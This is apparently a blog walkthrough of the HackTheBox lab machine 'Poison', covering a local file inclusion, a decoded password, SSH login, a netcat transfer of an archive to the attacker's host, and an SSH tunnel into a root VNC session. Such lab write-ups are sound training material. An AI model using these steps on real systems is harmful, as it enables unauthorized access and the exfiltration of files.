---
title: "Hackthebox Poison Walkthrough"
description: "Hackthebox Poison Walkthrough"
date: 2026-11-29 10:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Poison,Walkthrough,FreeBSD]
image :
    path : /assets/img/poison/banner.png
---

- Poison is a FreeBSD Easy Level Machine . we find a web app with a local file inclusion that lets us read a password backup off disk , decode it down to a usable password , ssh in as charix , then decrypt a secret archive to recover a VNC password and tunnel into a root owned VNC session for the win .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- starting with the nmap scan .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Poison]
└─$ nmap -sC -sV -p- 10.129.1.254 --min-rate=5000 -oN poison.nmap
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2 (FreeBSD 20161230; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.29 ((FreeBSD) PHP/5.6.32)
Service Info: OS: FreeBSD; CPE: cpe:/o:freebsd:freebsd
```

- so a FreeBSD box with ssh and an apache / php web server . browsing the site there is a little php tester that loads files through a view parameter , and it happily includes local files , so we have a classic LFI . poking at it i pulled a pwdbackup.txt file off the box .

![](/assets/img/poison/20251222221154.png)

![](/assets/img/poison/20251222221441.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the pwdbackup.txt file said the password had been encoded a bunch of times , and it was just base64 layered over and over . decoding it repeatedly until it stopped being base64 gave me a clean password .

![](/assets/img/poison/20251222221409.png)

```
Charix!2#4%6&8(0
```

- i tried to ssh in as charix with that password . a plain ssh attempt was refused because the server only offers keyboard-interactive , so i forced that method and skipped pubkey , and it let me in .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Poison]
└─$ ssh -o PreferredAuthentications=keyboard-interactive -o PubkeyAuthentication=no charix@10.129.1.254
(charix@10.129.1.254) Password for charix@Poison:
charix@Poison:~ % 
```

- in charix's home there was a secret.zip file . i copied it back to my machine with netcat and found it was encrypted , but the same charix password unlocked it , revealing a small secret file .

```
nc -lp 1234 > secret.zip

nc -w 3 10.10.14.69 1234 < secret.zip
```

- the user flag is sitting right there in charix's home directory .

```
charix@Poison:~ % cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- running linpeas and checking the process list showed a Xvnc server running as root , bound only to localhost on port 5901 . that secret file we decrypted out of the zip is actually the VNC password file .

```
root    608  Xvnc :1 -desktop X -httpd /usr/local/share/tightvnc/classes -auth /root/.Xauthority -geometry 1280x800 -depth 24 -rfbwait 120000 -rfbauth /root/.vnc/passwd -rfbport 5901 -localhost -nolisten tcp :1
```

```
charix@Poison:/tmp % sockstat -lP tcp
root     Xvnc       608   1  tcp4   127.0.0.1:5901        *:*
```

- since VNC is only listening on localhost i set up an ssh tunnel to forward port 5901 out to my machine , then connected a vnc viewer using the secret file as the password . that dropped me straight onto the root desktop .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Poison]
└─$ ssh -D 8070 -L5901:127.0.0.1:5901 charix@10.129.1.254
```

![](/assets/img/poison/20251223014100.png)

- the VNC session runs as root , so reading the root flag was the last step .

```
# cat /root/root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
